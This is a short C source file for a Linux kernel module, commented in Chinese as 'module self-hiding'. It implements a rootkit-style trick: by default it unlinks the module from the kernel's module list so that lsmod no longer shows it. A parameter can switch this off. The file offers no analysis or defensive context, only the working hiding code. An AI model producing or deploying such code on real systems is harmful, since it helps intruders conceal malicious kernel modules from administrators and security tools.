/* hide.c —— 模块自隐藏 */

#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/kobject.h>
#include <linux/list.h>
#include <linux/version.h>

#include "hide.h"

static int ox_hide = 1;
module_param(ox_hide, int, 0644);
MODULE_PARM_DESC(ox_hide, "1=从 module 链表摘除, lsmod 不可见(默认), 0=不隐藏");

void ox_hide_module(void)
{
	if (!ox_hide)
		return;

	list_del(&THIS_MODULE->list);
}
